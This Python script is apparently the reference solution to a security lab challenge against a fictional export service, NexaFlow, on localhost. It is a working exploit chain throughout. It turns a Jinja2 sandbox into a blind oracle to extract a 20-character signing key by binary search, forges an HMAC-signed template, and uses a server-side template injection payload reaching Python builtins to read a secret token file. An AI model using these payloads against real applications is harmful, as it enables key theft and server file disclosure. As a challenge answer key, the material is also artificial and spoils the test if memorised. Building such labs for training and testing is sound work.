#!/usr/bin/env python3
"""REST-INS-02 Signed exports: a pattern oracle to a trusted template. Reference solution.

    python3 solution.py --app http://127.0.0.1:8580

The chain:
  1. REST   GET /api/v2/exports announces POST /api/v2/exports/patterns:validate in its Link header      (feature)
  2. REST   patterns:validate renders a file name pattern in Jinja2's sandbox with the export settings,
            which hold the export signing key; the only answer is 200 (valid file name) or 422: a binary
            search over the key's 20 hex characters                                                  (blind)
  3. page   Reports -> Export templates: upload a template signed with HMAC-SHA256(key, body)        (feature)
  4. REST   POST /api/v2/exports/{id}/render: signed templates render in a plain Jinja2 Environment,
            so the template reaches Python's builtins and reads the node token                       (advanced)
Python 3 standard library only. Exit status 0: the node token was returned; 1: a step was blocked (the patched
build stops at step 2, and at step 4 when the signing key is already known).
"""
from __future__ import annotations

import argparse
import hashlib
import hmac
import html
import http.cookiejar
import json
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

TOKEN_FILE = "/srv/worker/secrets/node-token"
HEX = "0123456789abcdef"
KEY_LENGTH = 20
# A valid file name when the condition holds, "export/.csv" (not a file name) when it does not.
ORACLE = "export{%% if %s %%}{%% else %%}/{%% endif %%}.csv"
READ_TOKEN = "{{ cycler.__init__.__globals__.__builtins__.open('%s').read() }}" % TOKEN_FILE


class Blocked(Exception):
    """A step did not work: the patched build stops the chain here."""


class Response:
    def __init__(self, status: int, headers, text: str):
        self.status, self.headers, self.text = status, headers, text

    def json(self):
        return json.loads(self.text) if self.text else None


class NexaFlow:
    """NexaFlow through the gateway: a signed-in browser session for pages, the account's API key for the API."""

    def __init__(self, app: str, user: str, password: str):
        self.app = app.rstrip("/")
        self.browser = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.post_form("/login", {"username": user, "password": password})
        match = re.search(r"nfk_[0-9a-f]{32}", self.page("/account"))
        if not match:
            raise Blocked(f"could not sign in to NexaFlow as {user}")
        self.key = match.group(0)

    def page(self, path: str) -> str:
        with self.browser.open(self.app + path, timeout=60) as resp:
            return resp.read().decode()

    def post_form(self, path: str, fields: dict, csrf_from: str | None = None) -> tuple[int, str]:
        token = re.search(r'name="csrf_token" value="([^"]+)"', self.page(csrf_from or path)).group(1)
        data = urllib.parse.urlencode({**fields, "csrf_token": html.unescape(token)}).encode()
        try:
            with self.browser.open(self.app + path, data, timeout=60) as resp:
                return resp.status, resp.read().decode()
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode()

    def api(self, method: str, path: str, body=None, headers: dict | None = None,
            content_type: str = "application/json") -> Response:
        hdrs = {"X-API-Key": self.key, **(headers or {})}
        data = None
        if body is not None:
            data = body.encode() if isinstance(body, str) else json.dumps(body).encode()
            hdrs["Content-Type"] = content_type
        req = urllib.request.Request(self.app + path, data=data, method=method, headers=hdrs)
        try:
            with urllib.request.urlopen(req, timeout=60) as resp:
                return Response(resp.status, resp.headers, resp.read().decode())
        except urllib.error.HTTPError as err:
            return Response(err.code, err.headers, err.read().decode())


def step1_validate_route(nf: NexaFlow) -> str:
    r = nf.api("GET", "/api/v2/exports")
    link = re.search(r"<([^>]+)>", r.headers.get("Link") or "")
    if r.status != 200 or not link:
        raise Blocked(f"step 1: no Link header on GET /api/v2/exports ({r.status})")
    print(f"[1] GET /api/v2/exports  Link: {r.headers['Link']}")
    print(f"    settings: {r.json()['settings']}")
    return link.group(1)


def valid(nf: NexaFlow, route: str, pattern: str) -> bool:
    r = nf.api("POST", route, {"pattern": pattern})
    if r.status not in (200, 422):
        raise Blocked(f"step 2: unexpected answer {r.status}: {r.text[:200]}")
    return r.status == 200


def step2_signing_key(nf: NexaFlow, route: str) -> str:
    default = valid(nf, route, "{{ report.slug }}-{{ period }}.{{ exports.format }}")
    print(f"[2] the default pattern: {'200' if default else '422'}; with a space: "
          f"{'200' if valid(nf, route, '{{ report.name }}.csv') else '422'}")
    if not valid(nf, route, ORACLE % f"exports.signing_key is string and exports.signing_key|length == {KEY_LENGTH}"):
        raise Blocked("step 2: the pattern context holds no signing key (every check answers 422)")
    print(f"    exports.signing_key is a string of {KEY_LENGTH} characters")
    key, checks = "", 0
    for _ in range(KEY_LENGTH):              # the largest c with key >= prefix + c is the next character
        low, high = 0, len(HEX) - 1
        while low < high:
            mid = (low + high + 1) // 2
            checks += 1
            if valid(nf, route, ORACLE % f"exports.signing_key >= '{key + HEX[mid]}'"):
                low = mid
            else:
                high = mid - 1
        key += HEX[low]
    if not valid(nf, route, ORACLE % f"exports.signing_key == '{key}'"):
        raise Blocked(f"step 2: the extracted key {key} does not match")
    print(f"    export signing key {key} ({checks} checks, confirmed with ==)")
    return key


def upload(nf: NexaFlow, name: str, body: str, signature: str) -> str:
    """Reports -> Export templates -> Upload; returns the new template's id from the confirmation."""
    status, page = nf.post_form("/reports/export-templates", {"name": name, "body": body, "signature": signature})
    match = re.search(r"uploaded as (et_[0-9a-f]{8}) \((signed|unsigned)\)", html.unescape(page))
    if not match:
        error = re.search(r'<div class="flash flash-error"[^>]*>(.*?)</div>', page, re.S)
        raise Blocked(f"step 3: the upload was refused ({status}: {html.unescape(error.group(1)) if error else ''})")
    print(f"[3] uploaded {name!r} as {match.group(1)} ({match.group(2)})")
    return match.group(1)


def step3_signed_template(nf: NexaFlow, key: str) -> str:
    signature = hmac.new(key.encode(), READ_TOKEN.encode(), hashlib.sha256).hexdigest()
    return upload(nf, "Ageing summary", READ_TOKEN, signature)


def render(nf: NexaFlow, template_id: str) -> Response:
    return nf.api("POST", f"/api/v2/exports/{template_id}/render", {"report": 1})


def step4_node_token(nf: NexaFlow, template_id: str) -> str:
    r = render(nf, template_id)
    content = (r.json() or {}).get("content", "") if r.status == 200 else ""
    match = re.fullmatch(r"\s*([0-9a-f]{32})\s*", content)
    if not match:
        raise Blocked(f"step 4: the signed template did not read the file ({r.status}: {r.text[:200]})")
    print(f"[4] POST /api/v2/exports/{template_id}/render: signed={r.json()['signed']}, content {content.strip()}")
    return match.group(1)


def solve(args) -> str:
    nf = NexaFlow(args.app, args.user, args.password)
    print(f"[0] signed in as {args.user}; API key {nf.key[:8]}…")
    route = step1_validate_route(nf)
    key = step2_signing_key(nf, route)
    unsigned = upload(nf, "Ageing summary (unsigned)", READ_TOKEN, "")
    r = render(nf, unsigned)
    print(f"    rendering it unsigned: {r.status} {r.text.strip()[:160]}")
    template_id = step3_signed_template(nf, key)
    return step4_node_token(nf, template_id)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--app", default="http://127.0.0.1:8580", help="NexaFlow base URL")
    parser.add_argument("--user", default="leo.martins")
    parser.add_argument("--password", default="NexaFlow!2026")
    args = parser.parse_args()
    try:
        token = solve(args)
    except Blocked as exc:
        print(f"BLOCKED at {exc}")
        return 1
    print(f"OBJECTIVE: node token of api-ins-exports: {token}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
